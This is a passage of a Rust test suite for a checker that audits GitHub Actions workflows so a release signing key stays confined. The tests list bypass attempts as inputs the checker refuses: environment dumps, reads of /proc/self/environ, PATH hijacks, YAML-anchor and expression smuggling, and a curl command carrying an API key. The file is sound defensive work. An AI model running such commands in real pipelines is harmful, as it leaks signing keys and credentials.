        job("", "", clean).replace("jobs:\n", "defaults:\n  run:\n    shell: perl {0}\njobs:\n");
    assert!(
        !v(&wf_defaults).is_empty(),
        "workflow defaults reach the signing job"
    );

    // Other workflows: any secret off the allowlist is signing material.
    let other = |l: &str| signing_key_scope::other_workflow_secret_problems("x.yml", l);
    assert!(!other("      PIN: ${{ secrets.PKCS11_PIN }}\n").is_empty());
    assert!(!other("      K: ${{ secrets.RELEASE_SIGNING_KEY_HEX }}\n").is_empty());
    assert!(!other("      A: ${{ toJSON(secrets) }}\n").is_empty());
    assert!(other("      K: ${{ secrets.ANTHROPIC_API_KEY }}\n").is_empty());
    assert!(other("      K: ${{ secrets.CHAIN_DEPLOY_KEY }}\n").is_empty());
}

/// Second review round of the signing-job allowlist.
#[test]
fn signing_job_allowlist_closes_second_round_gaps() {
    let head = "name: x\non: push\n";
    let job = |runner: &str, step_env: &str, run: &str| {
        format!(
            "{head}jobs:\n  sign:\n    runs-on: {runner}\n    environment: release\n    steps:\n      - name: sign\n        env:\n          RELEASE_SIGNING_KEY_HEX: ${{{{ secrets.RELEASE_SIGNING_KEY_HEX }}}}\n{step_env}        run: |\n          {run}\n"
        )
    };
    let v = |s: &str| signing_key_scope::violations(s);
    let ok = "if [ -z \"$RELEASE_SIGNING_KEY_HEX\" ]; then echo none; fi";
    assert!(
        v(&job("ubuntu-latest", "", ok)).is_empty(),
        "{:?}",
        v(&job("ubuntu-latest", "", ok))
    );
    // 1. top-level keys after the jobs block.
    for tail in [
        "env:\n  K: x\n",
        "defaults:\n  run:\n    shell: perl {0}\n",
        "concurrency: x\n",
    ] {
        let wf = format!("{}{tail}", job("ubuntu-latest", "", ok));
        assert!(
            !v(&wf).is_empty(),
            "must catch a top-level key after jobs: {tail}"
        );
    }
    // 2. the key's value used other than in an emptiness test.
    for run in [
        "echo \"${RELEASE_SIGNING_KEY_HEX:0:32}\"",
        "echo \"$RELEASE_SIGNING_KEY_HEX\"",
        "test -n \"${RELEASE_SIGNING_KEY_HEX}\"",
    ] {
        assert!(
            !v(&job("ubuntu-latest", "", run)).is_empty(),
            "must catch: {run}"
        );
    }
    // 3. exact hosted runner labels only.
    for runner in [
        "ubuntu-builder",
        "[self-hosted, ubuntu-latest]",
        "${{ matrix.os }}",
    ] {
        assert!(
            !v(&job(runner, "", ok)).is_empty(),
            "must catch runner {runner}"
        );
    }
    for runner in ["ubuntu-latest", "ubuntu-24.04", "ubuntu-22.04"] {
        assert!(v(&job(runner, "", ok)).is_empty(), "{runner} is hosted");
    }
    // 4. non-block or quoted env keys.
    let flow = job("ubuntu-latest", "", ok).replace(
        "        env:\n          RELEASE",
        "        env: { BASH_ENV: x }\n        with:\n          RELEASE",
    );
    assert!(!v(&flow).is_empty(), "flow-form env is refused");
    assert!(
        !v(&job("ubuntu-latest", "          \"BASH_ENV\": x\n", ok)).is_empty(),
        "quoted env names are checked"
    );
    // 5. artifact actions pinned to the exact upstream commits.
    let fork = job("ubuntu-latest", "", ok).replace(
        "    steps:\n",
        "    steps:\n      - uses: actions/download-artifact@0123456789012345678901234567890123456789\n",
    );
    assert!(
        !v(&fork).is_empty(),
        "an unknown commit of an allowed action is refused"
    );
    // 6. other workflows may not use the release environment.
    assert!(!signing_key_scope::other_workflow_secret_problems(
        "x.yml",
        "    environment: release\n"
    )
    .is_empty());
    assert!(!signing_key_scope::other_workflow_secret_problems(
        "x.yml",
        "    environment:\n      name: release\n"
    )
    .is_empty());
}

/// Third review round: ways around "the key only in [ -z ]".
#[test]
fn signing_job_allowlist_closes_third_round_gaps() {
    let head = "name: x\non: push\n";
    let job = |step_env: &str, run: &str| {
        format!(
            "{head}jobs:\n  sign:\n    runs-on: ubuntu-latest\n    environment: release\n    steps:\n      - name: sign\n        env:\n          RELEASE_SIGNING_KEY_HEX: ${{{{ secrets.RELEASE_SIGNING_KEY_HEX }}}}\n{step_env}        run: |\n          {run}\n"
        )
    };
    let v = |s: &str| signing_key_scope::violations(s);
    let ok = "set -euo pipefail\n          got=$(sha256sum signer-bin/sign-manifest)\n          got=${got%% *}";
    assert!(v(&job("", ok)).is_empty(), "{:?}", v(&job("", ok)));
    for run in [
        "v=RELEASE_SIGNING_KEY_HEX; echo \"${!v:0:32}\"",
        "set",
        "set -x",
        "set | head -c 40",
        "cut -c1-32 /proc/self/environ",
    ] {
        assert!(!v(&job("", run)).is_empty(), "must catch: {run}");
    }
    // The presence-flag exemption is the exact comparison only.
    let sneaky = "          K: ${{ secrets.RELEASE_SIGNING_KEY_HEX != '' && secrets.RELEASE_SIGNING_KEY_HEX || '' }}\n";
    assert!(
        !v(&job(sneaky, "echo \"${K:0:32}\"")).is_empty(),
        "a key smuggled past the flag exemption"
    );
    let flag = "          HAS: ${{ secrets.RELEASE_SIGNING_KEY_HEX != '' }}\n";
    assert!(v(&job(flag, "echo \"has=$HAS\" >> \"$GITHUB_OUTPUT\"")).is_empty());
    // YAML anchors and merge keys.
    for env in [
        "          <<: *e\n",
        "          X: &e y\n",
        "          Y: *e\n",
    ] {
        assert!(
            !v(&job(env, ok)).is_empty(),
            "must catch YAML alias/anchor: {env}"
        );
    }
    // The release environment, however spelled, belongs to release.yml.
    let other = |l: &str| signing_key_scope::other_workflow_secret_problems("x.yml", l);
    for l in [
        "    environment: Release\n",
        "    environment: ${{ 'release' }}\n",
        "    environment:\n      url: https://x.invalid\n      name: RELEASE\n",
    ] {
        assert!(!other(l).is_empty(), "must catch: {l}");
    }
    assert!(other("    environment: staging\n").is_empty());
    // Fourth round: substitution hidden in an expansion, inline
    // assignments to banned names, and chmod of other files.
    for run in [
        "x=${x:-$(head -c 40 /proc/self/environ)}",
        "x=${x:-<(id)}",
        "PATH=manifest:$PATH",
        "LD_LIBRARY_PATH=manifest",
        "IFS=x",
        "chmod +x manifest/sha256sum",
        "chmod 755 signer-bin/sign-manifest",
    ] {
        assert!(!v(&job("", run)).is_empty(), "must catch: {run}");
    }
    assert!(v(&job("", "chmod +x signer-bin/sign-manifest")).is_empty());
    // Every keyword / grouping form reaches the same checks.
    for run in [
        "if false; then true; else chmod +x manifest/sha256sum; fi",
        "if false; then true; elif chmod +x manifest/x; then true; fi",
        "if false; then true; else PATH=manifest:$PATH; fi",
        "{ chmod +x manifest/x; }",
        "{ PATH=manifest:$PATH; }",
        "! chmod +x manifest/x",
        "( set )",
    ] {
        assert!(!v(&job("", run)).is_empty(), "must catch: {run}");
    }
    // The signer's own arguments are pinned too.
    let call = signing_key_scope::SIGNER_CALL;
    assert!(v(&job("", call)).is_empty(), "{:?}", v(&job("", call)));
    let environ = call.replacen("manifest/release.manifest.toml", "/proc/self/environ", 1);
    assert!(
        !v(&job("", &environ)).is_empty(),
        "a different signer input is refused"
    );
    for l in [
        "    environment: { name: release }\n",
        "    environment: [release]\n",
    ] {
        assert!(!other(l).is_empty(), "must catch: {l}");
    }
}

/// Fifth review round (reviewer-H @a4cf70ad): a `${{ ... }}` expression in
/// run text is pasted into the script by the runner before the shell
/// starts, so the key value would sit in the script outside the
/// `[ -z "$NAME" ]` rule. Secrets reach a step only through its env
/// mapping, and a signing job's run text holds no expression at all.
#[test]
fn signing_job_allowlist_refuses_expressions_in_run_text() {
    let head = "name: x\non: push\n";
    let job = |run: &str| {
        format!(
            "{head}jobs:\n  sign:\n    runs-on: ubuntu-latest\n    environment: release\n    steps:\n      - name: sign\n        env:\n          RELEASE_SIGNING_KEY_HEX: ${{{{ secrets.RELEASE_SIGNING_KEY_HEX }}}}\n        run: |\n          {run}\n"
        )
    };
    let v = |s: &str| signing_key_scope::violations(s);
    for run in [
        "echo \"k=${{ secrets.RELEASE_SIGNING_KEY_HEX }}\" >> \"$GITHUB_OUTPUT\"",
        "echo ${{ secrets.RELEASE_SIGNING_KEY_HEX }}",
        "echo k=${{ env.RELEASE_SIGNING_KEY_HEX }} >> \"$GITHUB_OUTPUT\"",
        "echo \"${{ secrets.OTHER_KEY }}\"",
        "echo \"${{secrets.release_signing_key_hex}}\"",
        "echo \"${{ github.event.inputs.tag }}\"",
    ] {
        assert!(!v(&job(run)).is_empty(), "must catch: {run}");
    }
    // Inline run text is run text too.
    let inline = format!(
        "{head}jobs:\n  sign:\n    runs-on: ubuntu-latest\n    environment: release\n    steps:\n      - name: sign\n        env:\n          RELEASE_SIGNING_KEY_HEX: ${{{{ secrets.RELEASE_SIGNING_KEY_HEX }}}}\n        run: echo ${{{{ secrets.RELEASE_SIGNING_KEY_HEX }}}}\n"
    );
    assert!(!v(&inline).is_empty(), "must catch an inline run");
    // The allowed shape (expressions only in env) stays green.
    let ok = "set -euo pipefail\n          got=$(sha256sum signer-bin/sign-manifest)\n          got=${got%% *}";
    assert!(v(&job(ok)).is_empty(), "{:?}", v(&job(ok)));

    // Any job: a secret in run text, even a non-signing one, is refused;
    // the same secret through the step's env mapping is fine, and a
    // non-secret expression in a build job's run text is fine.
    let build = |env: &str, run: &str| {
        format!(
            "{head}jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - name: build\n{env}        run: |\n          {run}\n"
        )
    };
    let deploy_env = "        env:\n          CHAIN_DEPLOY_KEY: ${{ secrets.CHAIN_DEPLOY_KEY }}\n";
    assert!(v(&build(deploy_env, "echo \"$CHAIN_DEPLOY_KEY\" > key")).is_empty());
    assert!(v(&build("", "echo \"m-${{ matrix.machine }}\"")).is_empty());
    for run in [
        "echo \"${{ secrets.CHAIN_DEPLOY_KEY }}\" > key",
        "echo \"${{ secrets.RELEASE_SIGNING_KEY_HEX }}\"",
        "echo \"${{ secrets['CHAIN_DEPLOY_KEY'] }}\"",
    ] {
        assert!(!v(&build("", run)).is_empty(), "must catch: {run}");
    }

    // Other workflows: secrets only through an env mapping as well.
    let other = |l: &str| signing_key_scope::other_workflow_secret_problems("x.yml", l);
    let wf = |env: &str, run: &str| {
        format!(
            "{head}jobs:\n  grade:\n    runs-on: ubuntu-latest\n    steps:\n      - name: grade\n{env}        run: |\n          {run}\n"
        )
    };
    let key_env = "        env:\n          ANTHROPIC_API_KEY: ${{ secrets.ANTHROPIC_API_KEY }}\n";
    assert!(other(&wf(key_env, "python3 grade.py")).is_empty());
    assert!(
        !other(&wf(
            "",
            "curl -H \"x-api-key: ${{ secrets.ANTHROPIC_API_KEY }}\" x.invalid"
        ))
        .is_empty(),
        "must catch a secret in another workflow's run text"
    );
}

/// Every action the release workflow uses is pinned by a full commit
/// SHA, not a movable tag.
#[test]
fn release_actions_are_pinned_by_commit_sha() {
    let wf = release_workflow();
    let mut unpinned = Vec::new();
    for (i, l) in wf.lines().enumerate() {
        let t = l.trim_start();
        if t.starts_with('#') {
            continue;
        }
        let Some(rest) = t.trim_start_matches('-').trim_start().strip_prefix("uses:") else {
            continue;
        };
        let spec = rest.split('#').next().unwrap_or("").trim();
        let pinned = spec
            .rsplit_once('@')
            .map(|(_, r)| r.len() == 40 && r.bytes().all(|b| b.is_ascii_hexdigit()))
            .unwrap_or(false);
        if !pinned {
            unpinned.push(format!("release.yml:{}: {spec}", i + 1));
        }
    }
    assert!(
        unpinned.is_empty(),
        "unpinned actions:\n{}",
        unpinned.join("\n")
    );
}
